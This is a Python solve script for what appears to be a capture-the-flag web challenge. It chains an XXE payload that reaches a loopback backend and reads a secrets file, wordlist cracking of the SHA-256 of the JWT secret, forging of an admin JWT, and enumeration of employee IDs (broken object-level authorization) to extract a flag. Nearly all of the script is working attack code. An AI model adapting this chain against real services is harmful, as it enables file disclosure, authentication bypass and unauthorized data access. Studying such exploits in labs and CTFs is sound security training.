#!/usr/bin/env python3
"""remote_side: XXE (loopback + file read) -> SHA-256 of the JWT secret -> crack -> forged admin JWT
-> BOLA over the masked super-admin id 348** -> flag.

usage: python3 solve.py <instance-link> --wordlist <file>     (e.g. rockyou.txt)
       python3 solve.py <instance-link> --secret <known secret>
(pip install requests pyjwt)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import argparse, hashlib, random, re, time
import warnings
import jwt, requests
warnings.filterwarnings("ignore")
import instance


def xxe(s, base, uri):
    x = (f'<?xml version="1.0"?><!DOCTYPE node [<!ENTITY f SYSTEM "{uri}">]>'
         '<node><name>n</name><host>h</host><description>&f;</description></node>')
    return s.post(f"{base}/config", data={"xml": x}, timeout=40).text


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("instance"); ap.add_argument("--wordlist"); ap.add_argument("--secret")
    a = ap.parse_args()
    if not (a.wordlist or a.secret):
        sys.exit("[-] give --wordlist (to crack the secret) or --secret")
    base = instance.base_of(a.instance)
    s = requests.Session(); s.headers.update(instance.UA)
    u = f"u{random.randint(10000, 99999)}"
    s.post(f"{base}/register", data={"username": u, "password": "pw-" + u}, timeout=15)
    s.post(f"{base}/login", data={"username": u, "password": "pw-" + u}, timeout=15)
    print(f"[+] registered + logged in as {u}")

    info = xxe(s, base, "http://127.0.0.1:9000/")
    path = re.search(r"/opt/rcm/secrets/[\w.]+", info)
    path = path.group(0) if path else "/opt/rcm/secrets/jwt.fingerprint"
    print(f"[+] XXE -> backend info page (127.0.0.1:9000) names the provisioning cache: {path}")
    fp = re.search(r"key_fingerprint = ([0-9a-f]{64})", xxe(s, base, "file://" + path)).group(1)
    print(f"[+] XXE file read -> sha256(JWT secret) = {fp}")

    secret = a.secret
    if not secret:
        t0 = time.time()
        with open(a.wordlist, "rb") as f:
            for line in f:
                w = line.rstrip(b"\r\n")
                if hashlib.sha256(w).hexdigest() == fp:
                    secret = w.decode(errors="replace"); break
        if not secret:
            sys.exit("[-] not in the wordlist")
        print(f"[+] cracked in {time.time() - t0:.1f}s: {secret}")
    elif hashlib.sha256(secret.encode()).hexdigest() != fp:
        sys.exit("[-] --secret does not match the fingerprint")

    tok = jwt.encode({"sub": u, "role": "admin", "exp": int(time.time()) + 3600}, secret, algorithm="HS256")
    for c in list(s.cookies):                      # replace our own rc_token, never send two
        if c.name == "rc_token":
            s.cookies.clear(c.domain, c.path, c.name)
    s.cookies.set("rc_token", tok)
    d = s.get(f"{base}/admin/directory", timeout=15).text
    print(f"[+] forged admin JWT; directory lists the super admin as {'348**' if '348**' in d else '?'}")
    for i in range(100):
        r = s.get(f"{base}/admin/employees/348{i:02d}", timeout=15)
        flag = instance.flag_in(r.text)
        if flag:
            print(f"[+] BOLA: /admin/employees/348{i:02d} is the super admin\n[+] flag: {flag}"); return
    sys.exit("[-] super admin not found in 34800-34899")


if __name__ == "__main__":
    main()
